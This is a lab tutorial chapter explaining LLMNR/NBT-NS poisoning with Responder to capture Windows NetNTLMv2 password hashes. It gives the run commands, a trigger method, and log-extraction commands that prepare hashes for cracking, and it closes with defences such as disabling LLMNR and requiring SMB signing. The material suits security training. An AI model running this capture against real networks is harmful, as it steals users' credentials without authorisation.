# 02 — Credential capture: LLMNR/NBT-NS poisoning with `Responder`

**Goal:** steal a Windows machine's password hash **without connecting to it** — even through
a fully-closed firewall. This is the showcase "only on an attack box" technique.

---

## The idea in plain English

When a Windows machine wants to reach another computer by name (e.g. you type `\\fileserv`
in Explorer), it resolves the name in this order:

1. **DNS** (the proper way).
2. If DNS fails, Windows **broadcasts to the whole local network**: *"Who is `fileserv`?"*
   using two legacy protocols — **LLMNR** and **NBT-NS**.

That second step is the flaw. The broadcast goes to **everyone**, and Windows **trusts
whoever answers first.** `Responder` answers *"That's me!"* — and to "log in" to our fake
server, Windows **automatically sends the logged-in user's username and a NetNTLMv2 hash of
their password**, silently, because it thinks it's talking to a real file server.

```
   Windows                 LAN broadcast                 Kali + Responder
      │   "who is fileserv?"  ──────────────────▶   (listening)
      │                                                   │
      │   ◀──────  "I am fileserv, authenticate to me"  ──┘
      │                                                   
      │   "sure!"  user + NetNTLMv2 hash  ──────────▶  🪤 captured
```

**The firewall never matters** — this is *outbound* traffic Windows volunteers.

---

## Running it

Responder must run as **root** (it binds privileged ports: UDP 137/138/53/5355, TCP 445/139/80…).

```bash
sudo responder -I eth0 -wv
```

| Flag | Meaning |
|------|---------|
| `-I eth0` | The interface to listen/poison on (use your LAN interface). |
| `-w` | Start the built-in **WPAD** rogue proxy server (catches more auth). |
| `-v` | Verbose output. |

Check `/etc/responder/Responder.conf` — make sure `LLMNR`, `NBTNS`, `MDNS`, `SMB`, and `HTTP`
are `On` (they are by default). Responder's rogue SMB/HTTP servers are what actually collect
the hash once a victim is poisoned.

## Triggering a capture (in the lab)

On the **Windows target**, cause a name lookup that will fail DNS and fall back to broadcast.
Press `Win + R` and enter a **made-up** share name:

```
\\fileserv
```

Any non-existent hostname works (`\\backup01`, `\\share123`). Windows broadcasts, Responder
answers, and the hash is captured **at the broadcast stage** — it doesn't matter that the
login then fails or that you don't know the password.

## Where the loot lands

```bash
# Human-readable, one file per victim/protocol:
sudo ls -l /usr/share/responder/logs/
sudo cat /usr/share/responder/logs/SMB-NTLMv2-SSP-*.txt
```

A captured hash looks like this (**example — not a real hash**):

```
labuser::LABPC:1122334455667788:A1B2C3...<long hex>...:0101000000000000...<more hex>...
│         │     │                │                      │
user      host  server challenge  NT proof              blob
```

Save **one** full line to a file for cracking:

```bash
grep '^labuser::' /usr/share/responder/logs/SMB-NTLMv2-SSP-*.txt | head -1 > hash.txt
```

➡️ Crack it next: **[03-cracking-hashcat.md](03-cracking-hashcat.md)**

---

## ⚠️ Stop Responder when you're done

Leave it running and it will keep poisoning your LAN. Stop it:

```bash
sudo pkill -f "responder -I"
```

(Responder is passive-ish — it doesn't rewrite ARP tables like [bettercap](05-mitm-bettercap.md) —
so there's no ARP to "restore", but you should still stop it.)

---

## 🛡️ Defense (do this on your real machines)

- **Disable LLMNR and NBT-NS** — this attack simply dies with nothing to answer.
- **Require SMB signing** — stops the hash from being *relayed* to other hosts.
- **Use long passphrases** — even a captured hash becomes uncrackable (see Phase 3).

Full steps: **[07-defenses.md](07-defenses.md)**.

➡️ Next: **[03-cracking-hashcat.md](03-cracking-hashcat.md)**
